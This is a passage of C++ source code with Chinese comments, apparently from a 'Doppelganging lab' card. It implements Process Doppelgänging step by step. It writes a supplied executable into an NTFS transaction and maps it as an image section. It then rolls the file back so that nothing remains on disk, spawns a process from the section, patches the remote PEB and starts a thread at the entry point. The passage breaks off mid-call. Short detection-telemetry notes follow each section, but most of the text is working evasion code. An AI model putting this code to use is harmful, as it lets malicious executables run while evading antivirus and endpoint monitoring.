        { "NtCreateSection",             reinterpret_cast<FARPROC*>(&a.pNtCreateSection) },
        { "NtRollbackTransaction",       reinterpret_cast<FARPROC*>(&a.pNtRollbackTransaction) },
        { "NtCreateProcessEx",           reinterpret_cast<FARPROC*>(&a.pNtCreateProcessEx) },
        { "NtQueryInformationProcess",   reinterpret_cast<FARPROC*>(&a.pNtQueryInformationProcess) },
        { "NtReadVirtualMemory",         reinterpret_cast<FARPROC*>(&a.pNtReadVirtualMemory) },
        { "NtWriteVirtualMemory",        reinterpret_cast<FARPROC*>(&a.pNtWriteVirtualMemory) },
        { "NtCreateThreadEx",            reinterpret_cast<FARPROC*>(&a.pNtCreateThreadEx) },
        { "RtlCreateProcessParametersEx",reinterpret_cast<FARPROC*>(&a.pRtlCreateProcessParametersEx) },
        { "RtlDestroyProcessParameters", reinterpret_cast<FARPROC*>(&a.pRtlDestroyProcessParameters) }
    };
    for (const auto& e : entries) {
        FARPROC p = GetProcAddress(a.hNtdll, e.name);  // 空指针表示该导出不存在
        if (!p) { which = e.name; return false; }  // 记录首个缺失符号名供 fatal 日志定位
        *e.out = p;  // 写入对应函数指针槽位
    }
    return true;  // 全部 10 个导出解析成功
}

// nt_to_rc：把失败的 NTSTATUS 归类为 D02 退出码；STATUS_ACCESS_DENIED/STATUS_INVALID_HANDLE 归 4（E_PERM），其余归 2（E_INTERNAL）。
static int nt_to_rc(NTSTATUS st) {
    return (st == CSKF_STATUS_ACCESS_DENIED || st == CSKF_STATUS_INVALID_HANDLE) ? 4 : 2;  // 拒绝访问与无效句柄归 4，其他失败归 2
}

// copy_same_addr：在远程进程按与本地完全相同的虚拟地址分配并写入连续内存块，是归一化 RTL_USER_PROCESS_PARAMETERS 内部指针无需重算的前提。输入进程句柄、本地起始地址与字节数；VirtualAllocEx 按 64 KiB 向下对齐、按 4 KiB 向上取整，核对返回基址与写入字节数，成功返回 true。
// 在远程进程以与本地完全相同的地址分配并写入连续内存块（归一化参数块的前提）。
// VirtualAllocEx 按 64 KiB 粒度向下对齐，故先显式对齐并核对返回基址，避免地址漂移。
static bool copy_same_addr(HANDLE hProcess, PVOID localStart, SIZE_T length) {
    ULONG_PTR start = reinterpret_cast<ULONG_PTR>(localStart);  // 取本地参数/环境块的起始地址
    ULONG_PTR aligned = start & ~static_cast<ULONG_PTR>(0xFFFF);  // 向下对齐到 64 KiB 分配粒度
    ULONG_PTR end = (start + length + 0xFFF) & ~static_cast<ULONG_PTR>(0xFFF);  // 向上对齐到 4 KiB 页粒度求结束地址
    SIZE_T span = static_cast<SIZE_T>(end - aligned);  // 计算实际向远程申请的总跨度
    if (VirtualAllocEx(hProcess, reinterpret_cast<LPVOID>(aligned), span,  // 在远程按对齐地址提交并保留；返回地址漂移即失败，不改写
                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE) != reinterpret_cast<LPVOID>(aligned)) {
        return false;
    }
    SIZE_T written = 0;  // 接收 NtWriteVirtualMemory 实际写入字节数
    NTSTATUS st = g_state.api.pNtWriteVirtualMemory(hProcess, localStart, localStart, length, &written);  // 源地址与目标地址同为本地指针值：远程同地址映射后可直接复用归一化偏移
    return st == CSKF_STATUS_SUCCESS && written == length;  // 必须成功且写满 length，防止短写导致参数块不完整
}

```
条件：见卡头前提；本段另需系统已加载 `ntdll.dll`（Windows 默认状态）；`copy_same_addr` 依赖 `VirtualAllocEx` 按 64 KiB 对齐返回所请求地址，仅在 `launch_and_wait` 中 `NtCreateProcessEx` 已创建进程对象后调用。
检测/噪声：GetModuleHandleW/GetProcAddress 查询 ntdll 导出在正常进程加载中普遍存在；`copy_same_addr` 的 `VirtualAllocEx` 与 `NtWriteVirtualMemory` 属主流程中的远程内存分配与写入，随主流程（参数与环境同地址拷贝）触发。

### 6. 四层配置合并、路径/卷/PE 校验与离线自检

本函数承接原 `main` 步骤 2–4：按 `--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT` 读入 JSON（≤1 MiB、无 BOM、合法 UTF-8、顶层对象），按 `命令行 > CSKF_* 环境变量 > JSON > 编译宏` 决议 `<PAYLOAD_PE>` 与 `<LOG_LEVEL>`，校验路径护栏、本地 NTFS 卷与 PE 头并输出 `config.loaded`/`fs.ntfs`/`pe.payload`。`--selftest` 时输出三条样例日志并置 `selftestDone=true` 后返回 0；参数、JSON、路径或 PE 错误经 `fail` 返回 1/3，不创建事务。

```cpp
// ProcessDoppelganging.cpp 第 6/9 段：四层配置合并、路径/卷/PE 校验与离线自检
// merge_config_and_validate：按 D02 四层优先级合并命令行、CSKF_* 环境变量、JSON 与编译宏，
// 校验 <PAYLOAD_PE> 路径护栏、本地 NTFS 卷与 PE32+ 头；--selftest 时输出三条样例日志并置 selftestDone。
// 输入 cliPayload/cliLevel/cliConfig（命令行层）、explicitPayload、selftest、waitMs；
// 输出 payloadPath（UTF-16）、img（载荷字节与入口元数据）、tempDir（系统临时目录）、selftestDone；
// 返回 0 表示校验通过或 selftest 完成，1/3 表示参数/JSON/PE 校验失败（已写 fatal/fs.ntfs/pe.payload 日志）。
static int merge_config_and_validate(const std::string& cliPayload, const std::string& cliLevel,
                                     const std::string& cliConfig, bool explicitPayload, bool selftest,
                                     int waitMs, std::wstring& payloadPath, PayloadImage& img,
                                     wchar_t (&tempDir)[MAX_PATH], bool& selftestDone) {
    // 2) 配置入口：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT；显式路径不可读退出 1
    log_line(LogLevel::DEBUG, "config.load", 0, "start merging D02 config layers");  // DEBUG 级记录开始合并，默认 INFO 阈值下不输出
    const char* envCfg = std::getenv("CSKF_CONFIG");  // 空环境变量按未设置处理，不覆盖其他层
    bool explicitCfg = !cliConfig.empty() || (envCfg && *envCfg);  // 显式性由命令行或非空 CSKF_CONFIG 决定
    std::string cfgPath = !cliConfig.empty() ? cliConfig : ((envCfg && *envCfg) ? envCfg : CSKF_CONFIG_DEFAULT);  // 按优先级确定配置文件路径
    std::map<std::string, JVal> cfg;
    if (!cfgPath.empty()) {  // 默认配置文件不存在时跳过 JSON 层，显式路径失败才退出
        std::ifstream f(cfgPath, std::ios::binary);
        if (!f) { if (explicitCfg) return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "explicit config file missing or unreadable"); }
        else {
            std::string text((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());  // 以二进制读入整个配置文件并做字节级校验
            if (text.size() > 1024 * 1024) return fail(LogLevel::ERROR, "fatal", 3, "E_JSON", "config exceeds 1 MiB");  // 超过 1 MiB 归 E_JSON(3)
            if (text.size() >= 3 && static_cast<unsigned char>(text[0]) == 0xEF &&  // 拒绝 UTF-8 BOM（EF BB BF）
                static_cast<unsigned char>(text[1]) == 0xBB && static_cast<unsigned char>(text[2]) == 0xBF)
                return fail(LogLevel::ERROR, "fatal", 3, "E_JSON", "UTF-8 BOM not allowed");
            if (!valid_utf8(text)) return fail(LogLevel::ERROR, "fatal", 3, "E_JSON", "config is not valid UTF-8");  // 非合法 UTF-8 归 E_JSON(3)
            if (!JsonParser(text).parse(cfg)) return fail(LogLevel::ERROR, "fatal", 3, "E_JSON", "invalid JSON config");  // 严格 JSON 对象语法、重复键与尾随内容检查
        }
    }

    // 3) 四层合并：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏
    auto it = cfg.find("payload_pe");  // 字段类型非字符串归 E_VERIFY(3)，不打印字段值
    if (it != cfg.end() && !it->second.isString) return fail(LogLevel::ERROR, "fatal", 3, "E_VERIFY", "payload_pe must be a string");
    it = cfg.find("log_level");  // log_level 同样要求字符串类型
    if (it != cfg.end() && !it->second.isString) return fail(LogLevel::ERROR, "fatal", 3, "E_VERIFY", "log_level must be a string");
    const char* envPayload = std::getenv("CSKF_PAYLOAD_PE");  // 读取 CSKF_PAYLOAD_PE 与 CSKF_LOG_LEVEL 环境层
    const char* envLevel = std::getenv("CSKF_LOG_LEVEL");
    auto cfg_str = [&](const char* key, const char* def) {  // cfg_str lambda：按 key 取 JSON 字符串值，缺失时返回编译期默认宏
        auto k = cfg.find(key); return k != cfg.end() ? k->second.str : std::string(def);
    };
    std::string payloadStr = explicitPayload ? cliPayload :  // 按优先级决议 <PAYLOAD_PE>，仅宏默认值时后续显式性检查会拒绝
        ((envPayload && *envPayload) ? envPayload : cfg_str("payload_pe", CSKF_PAYLOAD_PE_DEFAULT));
    std::string levelStr = !cliLevel.empty() ? cliLevel :  // 按优先级决议 <LOG_LEVEL>
        ((envLevel && *envLevel) ? envLevel : cfg_str("log_level", CSKF_LOG_LEVEL_DEFAULT));
    if (!level_from_str(levelStr, g_minLevel)) return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "log_level enum invalid");  // 日志级别非法归 E_ARG(1)
    if (!valid_utf8(payloadStr)) return fail(LogLevel::ERROR, "fatal", 3, "E_VERIFY", "payload path is not valid UTF-8");  // 载荷路径非合法 UTF-8 归 E_VERIFY(3)
    payloadPath = utf8_to_wide(payloadStr);  // 转为 UTF-16 并写回 out 参数，供 Win32 宽字符 API 使用
    std::string why;
    if (!path_allowed(payloadPath, why)) return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", why);  // 路径护栏：长度、系统目录/Program Files 与当前程序自身
    // 只有编译期占位符默认值可用时拒绝；正式运行必须显式注入自备 PE。
    if (!explicitPayload && !(envPayload && *envPayload) && !cfg.count("payload_pe"))  // 正式运行必须显式提供 <PAYLOAD_PE>，仅靠编译宏占位符时退出 1
        return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "payload_pe must be provided explicitly (CLI/env/JSON)");
    int unknown = static_cast<int>(cfg.size()) - static_cast<int>(cfg.count("payload_pe")) - static_cast<int>(cfg.count("log_level"));  // 未知 JSON 字段仅统计数量，不打印字段名与值
    if (unknown > 0) log_line(LogLevel::WARN, "config.unknown", 0, "ignored unknown config fields", "", unknown);  // 计数 WARN，用 bytes 字段承载忽略的字段数
    log_line(LogLevel::INFO, "config.loaded", 0, "config loaded: payload=" + payloadStr +  // 记录合并后的路径、等待毫秒、日志级别与 selftest 标记，不含配置原文
             " wait_ms=" + std::to_string(waitMs) + " log_level=" + levelStr + " selftest=" + (selftest ? "1" : "0"));

    // 4) 临时目录与 NTFS 检查 + PE 校验（selftest 到此为止）。
    // tempDir 由 main 传入并在此填充系统临时目录，供事务链与后续进程参数复用
    DWORD tdLen = GetTempPathW(MAX_PATH, tempDir);
    if (tdLen == 0 || tdLen > MAX_PATH) return fail(LogLevel::ERROR, "fatal", 1, "E_ARG", "cannot resolve temp directory");  // 无法解析临时目录归 E_ARG(1)
    if (!volume_is_local_ntfs(tempDir)) return fail(LogLevel::ERROR, "fs.ntfs", 3, "E_VERIFY", "temp volume is not local NTFS; TxF unavailable");  // TxF 仅支持本地 NTFS；不满足时 fs.ntfs 事件退出 3，不走替代写盘
    log_line(LogLevel::INFO, "fs.ntfs", 0, "temp volume verified: fs=NTFS drive=fixed");  // 记录卷检查通过
    // img 由 main 传入并在此填充已校验载荷字节与入口元数据
    if (!load_and_validate_pe(payloadPath, img, why)) return fail(LogLevel::ERROR, "fatal", 3, "E_VERIFY", why);
    char hSize[16], hEntry[16];  // 把 SizeOfImage 与入口 RVA 格式化为十六进制供日志使用
    std::snprintf(hSize, sizeof(hSize), "%x", img.sizeOfImage); std::snprintf(hEntry, sizeof(hEntry), "%x", img.entryRva);
    log_line(LogLevel::INFO, "pe.payload", 0, "payload PE32+ AMD64 verified: size_of_image=0x" +  // 记录 PE 元信息与文件字节数
             std::string(hSize) + " entry_rva=0x" + hEntry, "", static_cast<long long>(img.bytes.size()));
    if (selftest) {  // --selftest 仅输出三条样例日志并返回 0，不调用任何 TxF/NT 进程 API
        log_line(LogLevel::INFO, "selftest.begin", 0, "selftest start");
        log_line(LogLevel::INFO, "selftest.log", 0, "selftest jsonl format ok");
        log_line(LogLevel::INFO, "selftest.ok", 0, "selftest finished without TxF or process APIs");
        selftestDone = true;  // 置位短路标记，main 直接返回 0
        return 0;
    }
    return 0;  // 配置、卷与 PE 均校验通过，继续主流程
}
```
条件：见卡头前提；本段另需 `<PAYLOAD_PE>` 显式来自命令行、环境变量或 JSON，且临时目录所在卷为本地固定 NTFS；`--selftest` 只做离线校验，不调用 TxF 或进程 API。
检测/噪声：读取配置与 PE 属本地文件访问（可产生文件读取遥测）；`config.unknown` 只记计数 WARN 不打印字段值；本函数不创建事务、进程或远程线程。

### 7. TxF 事务写盘、SEC_IMAGE 建节与回滚

本函数承接原 `main` 步骤 5–11：先解析 ntdll 的 10 个导出，用 `GetTempFileNameW` 生成唯一路径并立即 `DeleteFileW` 删除占位文件，再 `CreateTransaction` → `CreateFileTransactedW(CREATE_NEW)` → `NtWriteFile` 写入载荷 → 在事务活动且文件句柄未关闭时 `NtCreateSection(SEC_IMAGE)`，随后关闭事务文件句柄并 `NtRollbackTransaction(hTx, TRUE)`。输出 `hSectionOut` 与 `txPath`，成功返回 0；导出缺失、文件/事务/建节/回滚失败按原逻辑经 `fail` 返回 1/2/4 并清理全局句柄。

```cpp
// ProcessDoppelganging.cpp 第 7/9 段：TxF 事务写盘、SEC_IMAGE 建节与回滚
// run_tx_image_chain：生成并删除临时占位文件，执行 TxF 事务写盘、建立 SEC_IMAGE 映像节，
// 再关闭事务文件句柄并回滚事务，使磁盘上不存在该文件而 hSection 仍有效。
// 输入 tempDir（临时目录）与 img（载荷字节）；输出 hSectionOut（映像节句柄）与 txPath（已回滚路径）；
// 返回 0 成功，1/2/4 为失败（已写 fatal/temp.delete/tx.create/file.transacted/file.write/section.image/
// file.close/tx.rollback 日志，并由 fail 调用 g_state.close_all 完成清理）。
static int run_tx_image_chain(const wchar_t* tempDir, PayloadImage& img,
                              HANDLE& hSectionOut, wchar_t (&txPath)[MAX_PATH]) {
    // 5) 动态解析 ntdll 导出；缺失任一符号直接退出 2。
    std::string missing;  // 首个缺失符号名由 resolve_nt_api 写回
    if (!resolve_nt_api(g_state.api, missing)) return fail(LogLevel::ERROR, "fatal", 2, "E_INTERNAL", "ntdll export missing: " + missing);  // 解析失败记 fatal/E_INTERNAL，此时未创建事务或进程
    log_line(LogLevel::INFO, "api.resolved", 0, "ntdll exports resolved");  // 记录 10 个导出全部就绪

    // 6) 生成唯一临时路径并删除占位文件，保证回滚后磁盘上不存在该文件。
    // txPath 为由 main 传入的数组，接收 GetTempFileNameW 生成的唯一临时路径
    if (!GetTempFileNameW(tempDir, L"csk", 0, txPath)) return fail(LogLevel::ERROR, "fatal", 1, "E_NOT_FOUND", "GetTempFileNameW failed");  // 生成失败归 E_NOT_FOUND(1)，不创建事务
    g_state.txPath = txPath;  // 登记路径供清理函数检查回滚后残留文件
    if (!DeleteFileW(txPath)) {  // 立即删除占位文件，使事务内 CREATE_NEW 与回滚后磁盘均不存在该路径
        int rc = (GetLastError() == ERROR_ACCESS_DENIED) ? 4 : 2;  // 拒绝访问归 4/E_PERM，其余归 2/E_INTERNAL
        return fail(LogLevel::ERROR, "temp.delete", rc, nullptr, "cannot remove temp placeholder");  // 删除失败经 fail 写事件并清理全局状态
    }
    log_line(LogLevel::DEBUG, "temp.delete", 0, "temp placeholder removed before transaction");  // DEBUG 级记录占位文件已删除

    // 7) 开始 KTM 事务。失败返回 INVALID_HANDLE_VALUE（非 nullptr）。
    HANDLE hTx = CreateTransaction(nullptr, nullptr, 0, 0, 0, 0, nullptr);  // 描述、选项、隔离级别与标志均为 0，不尝试升级为分布式事务
    if (hTx == INVALID_HANDLE_VALUE) {  // 拒绝访问归 4/E_PERM，其余归 2/E_INTERNAL
        DWORD err = GetLastError();  // 保留 Win32 错误码供日志
        return fail(LogLevel::ERROR, "tx.create", err == ERROR_ACCESS_DENIED ? 4 : 2, nullptr,
                    "CreateTransaction failed: win32=" + std::to_string(err));
    }
    g_state.hTransaction = hTx;  // 登记事务句柄供守卫关闭；最后句柄关闭时 KTM 自动回滚
    log_line(LogLevel::INFO, "tx.create", 0, "KTM transaction created");  // 记录事务已建立

    // 8) 事务内创建临时文件：CREATE_NEW + 无共享；hTransaction 必须来自同一 CreateTransaction
    HANDLE hFile = CreateFileTransactedW(txPath, GENERIC_READ | GENERIC_WRITE, 0, nullptr,  // GENERIC_READ|GENERIC_WRITE 满足 NtWriteFile 与 SEC_IMAGE 映像解析需要
                                         CREATE_NEW, FILE_ATTRIBUTE_NORMAL, nullptr, hTx, nullptr, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {  // 拒绝访问或 TxF 不支持（ERROR_TRANSACTIONS_UNSUPPORTED_REMOTE）归 4，其余归 2
        DWORD err = GetLastError();  // 保留 Win32 错误码
        return fail(LogLevel::ERROR, "file.transacted",
                    (err == ERROR_ACCESS_DENIED || err == ERROR_TRANSACTIONS_UNSUPPORTED_REMOTE) ? 4 : 2,
                    nullptr, "CreateFileTransactedW failed: win32=" + std::to_string(err));
    }
    g_state.hFile = hFile;  // 登记事务文件句柄
    log_line(LogLevel::INFO, "file.transacted", 0, "transacted file created in dirty view");  // 记录脏视图中的事务性文件已建立

    // 9) NtWriteFile 写入 PE 字节：显式 ByteOffset=0，核对 iosb.Status 与 Information。
    LARGE_INTEGER offset = {}; CSKF_IO_STATUS_BLOCK iosb = {};  // 零初始化偏移与 I/O 状态块；ByteOffset=0 表示从文件开头写
    NTSTATUS st = g_state.api.pNtWriteFile(hFile, nullptr, nullptr, nullptr, &iosb,  // 通过事务文件句柄写入整块载荷，保持事务上下文
                                           img.bytes.data(), static_cast<ULONG>(img.bytes.size()), &offset, nullptr);
    if (st != CSKF_STATUS_SUCCESS || iosb.Information != img.bytes.size())  // 返回码非成功或短写都失败，按 NTSTATUS 归类退出码
        return fail(LogLevel::ERROR, "file.write", nt_to_rc(st), nullptr,
                    "NtWriteFile failed or short write: ntstatus=0x" + hex_nt(st));
    log_line(LogLevel::INFO, "file.write", 0, "payload written to transacted file", "", static_cast<long long>(iosb.Information));  // 记录实际写入字节数

    // 10) 回滚前建立 SEC_IMAGE 映像节：内核按事务脏视图解析 PE 并持有底层文件对象。
    // MaximumSize/ObjectAttributes 为 nullptr；PAGE_READONLY 是 SEC_IMAGE 的常规保护值。
    HANDLE hSection = nullptr;
    st = g_state.api.pNtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr, nullptr,  // 对事务文件句柄调用 NtCreateSection(SEC_IMAGE)，必须在事务活动且文件句柄未关闭时完成
                                      PAGE_READONLY, CSKF_SEC_IMAGE, hFile);
    if (st != CSKF_STATUS_SUCCESS || !hSection)  // 较新系统或策略可能限制事务文件映像；失败按 NTSTATUS 归类 2 或 4，不回退非事务写盘
        return fail(LogLevel::ERROR, "section.image", nt_to_rc(st), nullptr,
                    "NtCreateSection(SEC_IMAGE) failed (newer OS or policy may restrict transacted image): ntstatus=0x" + hex_nt(st));
    g_state.hSection = hSection;  // 登记节句柄供后续建进程与失败清理
    hSectionOut = hSection;  // 将回滚后仍有效的节句柄回传 main 供建进程使用
    log_line(LogLevel::INFO, "section.image", 0, "SEC_IMAGE section created from transacted file");  // 记录映像节创建成功

    // 11) 必须在回滚前关闭事务文件句柄，再回滚事务；回滚后 hSection 仍有效。
    CloseHandle(hFile); hFile = INVALID_HANDLE_VALUE; g_state.hFile = INVALID_HANDLE_VALUE;  // 三处同步置为 INVALID_HANDLE_VALUE，保证清理幂等
    log_line(LogLevel::DEBUG, "file.close", 0, "transacted file handle closed before rollback");  // DEBUG 级记录事务文件句柄已关闭
    st = g_state.api.pNtRollbackTransaction(hTx, TRUE);  // Wait=TRUE 等待回滚完成；目录项撤销后节仍引用底层文件对象
    if (st != CSKF_STATUS_SUCCESS)  // 回滚失败按 NTSTATUS 归类，不继续创建进程
        return fail(LogLevel::ERROR, "tx.rollback", nt_to_rc(st), nullptr,
                    "NtRollbackTransaction failed: ntstatus=0x" + hex_nt(st));
    CloseHandle(hTx); hTx = INVALID_HANDLE_VALUE; g_state.hTransaction = INVALID_HANDLE_VALUE;  // 回滚成功后关闭事务句柄并同步全局状态
    log_line(LogLevel::INFO, "tx.rollback", 0, "transaction rolled back, section retained");  // 记录回滚成功且节保留
    return 0;  // 事务回滚与映像节保留均成功
}
```
条件：见卡头前提；本段另需临时目录在本地 NTFS 卷、ntdll 导出齐全且不被组策略/EDR 阻止 TxF；较新系统或策略限制事务文件映像时按原失败分支退出，不回退非事务写盘。
检测/噪声：事务 API 遥测（`CreateTransaction`、`CreateFileTransactedW`、KTM 事务对象、NTFS minifilter 事务日志）、占位文件删除与 `NtCreateSection(SEC_IMAGE)`、`NtRollbackTransaction`；详见「对应检测观测」。

### 8. 由节建进程、归一化参数构造与等待清理

本函数承接原 `main` 步骤 12–17：以保留的 `hSection` 调用 `NtCreateProcessEx`，读远程 PEB 计算 `entryVa`，用 `CreateEnvironmentBlock` 与 `RtlCreateProcessParametersEx(NORMALIZED)` 构造参数并同地址写入远程、补丁 `PEB.ProcessParameters`，再由 `NtCreateThreadEx` 在入口启动首线程并等待退出。成功返回 0，权限错误返回 4，其余运行期/超时/非 0 退出码返回 2；所有出口都调用 `g_state.close_all` 完成清理，日志事件与退出码与原 `main` 一致。

```cpp
// ProcessDoppelganging.cpp 第 8/9 段：由节建进程、归一化参数构造与等待清理
// launch_and_wait：由保留的 SEC_IMAGE 节创建进程对象，读远程 PEB 计算入口，构造归一化参数并
// 按同地址写入远程、更新 PEB.ProcessParameters，再用 NtCreateThreadEx 启动首线程并等待退出。
// 输入 img（entryRva）、tempDir（临时目录）、hSection（映像节）、txPath（已回滚路径）、waitMs（超时）；
// 返回 0 成功、2 运行期或超时失败、4 权限失败；所有出口均调用 g_state.close_all 清理句柄与残留文件。
static int launch_and_wait(PayloadImage& img, const wchar_t* tempDir, HANDLE hSection,
                           const wchar_t* txPath, int waitMs) {
    NTSTATUS st = CSKF_STATUS_SUCCESS;  // 承接本函数各 NT API 返回状态，行为与原 main 内联变量一致
    // 12) 以该 Section 作为主模块创建进程对象（尚无线程）；PS_INHERIT_HANDLES 允许继承，
    // 权限集合覆盖读 PEB、写参数与建线程、以及失败时终止。
    const ACCESS_MASK procAccess = PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | PROCESS_VM_WRITE |  // 汇总所需进程访问权限
                                   PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD | PROCESS_SET_INFORMATION | PROCESS_TERMINATE;
    HANDLE hProcess = nullptr;
    st = g_state.api.pNtCreateProcessEx(&hProcess, procAccess, nullptr, CSKF_NT_CURRENT_PROCESS,  // ParentProcess 用伪句柄 -1，DebugPort/ExceptionPort 为 nullptr，InJob=FALSE
                                        CSKF_PS_INHERIT_HANDLES, hSection, nullptr, nullptr, FALSE);
    if (st != CSKF_STATUS_SUCCESS || !hProcess)  // 失败按 NTSTATUS 归类，无进程对象残留
        return fail(LogLevel::ERROR, "process.create", nt_to_rc(st), nullptr,
                    "NtCreateProcessEx failed: ntstatus=0x" + hex_nt(st));
    g_state.hProcess = hProcess; g_state.processCreated = true;  // 登记进程句柄并标记进程已创建，供失败守卫调用 TerminateProcess
    log_line(LogLevel::INFO, "process.create", 0, "process created from section: pid=" + std::to_string(GetProcessId(hProcess)));  // 记录由节创建的进程 PID

    // 13) 读取远程 PEB：ProcessBasicInformation=0，x64 PEB.ImageBaseAddress 在 +0x10。
    CSKF_PROCESS_BASIC_INFORMATION pbi = {}; ULONG retLen = 0;  // 清零 PBI 缓冲与返回长度
    st = g_state.api.pNtQueryInformationProcess(hProcess, 0, &pbi, sizeof(pbi), &retLen);  // 查询 ProcessBasicInformation 获取 PebBaseAddress
    if (st != CSKF_STATUS_SUCCESS || !pbi.PebBaseAddress)  // 查询失败或 PEB 地址为空即拒绝
        return fail(LogLevel::ERROR, "peb.read", nt_to_rc(st), nullptr, "NtQueryInformationProcess failed");
    CSKF_PEB_MIN remotePeb = {}; SIZE_T pebRead = 0;  // 读取 PEB 前 0x28 字节到 CSKF_PEB_MIN
    st = g_state.api.pNtReadVirtualMemory(hProcess, pbi.PebBaseAddress, &remotePeb, sizeof(remotePeb), &pebRead);  // 通过 NtReadVirtualMemory 从子进程读取 PEB
    if (st != CSKF_STATUS_SUCCESS || pebRead != sizeof(remotePeb) || !remotePeb.ImageBaseAddress)  // 必须读满结构且 ImageBaseAddress 非空
        return fail(LogLevel::ERROR, "peb.read", nt_to_rc(st), nullptr, "NtReadVirtualMemory(PEB) failed");
    PVOID entryVa = reinterpret_cast<PVOID>(reinterpret_cast<ULONG_PTR>(remotePeb.ImageBaseAddress) + img.entryRva);  // 入口地址 = 内核按首选基址映射得到的 ImageBaseAddress + AddressOfEntryPoint
    log_line(LogLevel::INFO, "peb.read", 0, "PEB read: entry computed from ImageBaseAddress + AddressOfEntryPoint");  // 记录入口计算依据，不写 PE 内容

    // 14) 构造归一化进程参数：ImagePathName/CommandLine 指向已回滚、磁盘不存在的 txPath，
    // 使「进程路径指向的文件不存在」成为稳定可观测判据；环境块从当前进程继承。
    CSKF_UNICODE_STRING uImage = {}, uDir = {}, uDll = {}, uTitle = {};  // 四个 UNICODE_STRING 描述映像路径、当前目录、DLL 路径与窗口标题
    auto init_us = [](CSKF_UNICODE_STRING& u, const std::wstring& s) {  // init_us lambda：从 std::wstring 填充 UNICODE_STRING，Length 为字节数、MaximumLength 含 NUL
        u.Buffer = const_cast<PWSTR>(s.c_str());
        u.Length = static_cast<USHORT>(s.size() * sizeof(wchar_t));
        u.MaximumLength = static_cast<USHORT>(u.Length + sizeof(wchar_t));
    };
    std::wstring imgName(txPath), dirName(tempDir), dllDir = L"C:\\Windows\\System32", title = L"CSKF Doppelganging Lab";  // 映像路径取临时路径，目录取系统临时目录，DllPath/标题为固定无害值
    if (imgName.size() * sizeof(wchar_t) > 0xFFF0 || dirName.size() * sizeof(wchar_t) > 0xFFF0)  // UNICODE_STRING.Length 为 USHORT，超 0xFFF0 字节会溢出，提前拒绝
        return fail(LogLevel::ERROR, "params.build", 1, "E_ARG", "parameter string too long");  // 参数字符串过长归 E_ARG(1)
    init_us(uImage, imgName); init_us(uDir, dirName); init_us(uDll, dllDir); init_us(uTitle, title);  // 初始化四个 UNICODE_STRING
    if (!CreateEnvironmentBlock(&g_state.env, nullptr, TRUE))  // 继承当前进程环境块，失败归 E_PERM(4)
        return fail(LogLevel::ERROR, "params.build", 4, "E_PERM", "CreateEnvironmentBlock failed");
    st = g_state.api.pRtlCreateProcessParametersEx(&g_state.params, &uImage, &uDll, &uDir, &uImage,  // 构造归一化进程参数块，内部 Buffer 存相对参数块基址的偏移
                                                   g_state.env, &uTitle, nullptr, nullptr, nullptr,
                                                   CSKF_RTL_USER_PROC_PARAMS_NORMALIZED);
    if (st != CSKF_STATUS_SUCCESS || !g_state.params)  // 构造失败按 NTSTATUS 归类
        return fail(LogLevel::ERROR, "params.build", nt_to_rc(st), nullptr, "RtlCreateProcessParametersEx failed");
    PCSKF_RTL_USER_PROCESS_PARAMETERS params = g_state.params;  // 缓存本地参数块指针供同地址写入与 PEB 更新
    if (params->Environment != g_state.env || params->EnvironmentSize == 0 || params->Length < sizeof(*params))  // 核对参数块布局：环境指针一致、环境大小非零、长度覆盖结构体头部
        return fail(LogLevel::ERROR, "params.build", 2, nullptr, "unexpected RTL_USER_PROCESS_PARAMETERS layout");  // 布局异常按 E_INTERNAL(2) 拒绝，避免写入错误参数
    log_line(LogLevel::INFO, "params.build", 0, "normalized process parameters built", "", params->Length);  // 记录参数块长度（bytes 字段）

    // 15) 参数块与环境块按本地原地址写入远程进程，再更新远程 PEB.ProcessParameters（+0x20）。
    PVOID pStart = params, eStart = params->Environment;  // 分别取参数块与环境块起始地址
    ULONG_PTR lo = std::min(reinterpret_cast<ULONG_PTR>(pStart), reinterpret_cast<ULONG_PTR>(eStart));  // 求两者覆盖范围的下界
    ULONG_PTR hi = std::max(reinterpret_cast<ULONG_PTR>(pStart) + params->Length,  // 上界取各自长度之和的较大者，覆盖两块内存
                            reinterpret_cast<ULONG_PTR>(eStart) + params->EnvironmentSize);
    if (!copy_same_addr(hProcess, reinterpret_cast<PVOID>(lo), static_cast<SIZE_T>(hi - lo)))  // 在同地址分配并写入远程，任一环节失败按 E_INTERNAL(2) 退出
        return fail(LogLevel::ERROR, "params.copy", 2, nullptr, "same-address remote allocation/write failed");  // 同地址分配因 64 KiB 对齐冲突可能失败，本卡不实现复杂重定位
    log_line(LogLevel::INFO, "params.copy", 0, "parameters and environment copied at identical addresses", "", static_cast<long long>(hi - lo));  // 记录同地址拷贝的总字节数
    PVOID* pebParamsField = reinterpret_cast<PVOID*>(reinterpret_cast<ULONG_PTR>(pbi.PebBaseAddress) + offsetof(CSKF_PEB_MIN, ProcessParameters));  // 远程 PEB.ProcessParameters 字段地址 = PebBaseAddress + offsetof(CSKF_PEB_MIN, ProcessParameters)
    SIZE_T written = 0;  // 接收实际写入字节数
    st = g_state.api.pNtWriteVirtualMemory(hProcess, pebParamsField, &pStart, sizeof(PVOID), &written);  // 只改写远程 PEB 的 ProcessParameters 一个指针，归一化偏移因此全部有效
    if (st != CSKF_STATUS_SUCCESS || written != sizeof(PVOID))  // 失败或短写按 NTSTATUS 归类
        return fail(LogLevel::ERROR, "peb.update", nt_to_rc(st), nullptr, "cannot patch remote PEB.ProcessParameters");
    log_line(LogLevel::INFO, "peb.update", 0, "remote PEB ProcessParameters patched");  // 记录 PEB 参数指针已更新

    // 16) NtCreateThreadEx 直接在 PE 入口启动首线程；不经过 LdrpInitializeProcess。
    HANDLE hThread = nullptr;
    st = g_state.api.pNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, hProcess,  // 以 THREAD_ALL_ACCESS 在自建进程创建首线程，StartRoutine=entryVa、Argument=nullptr
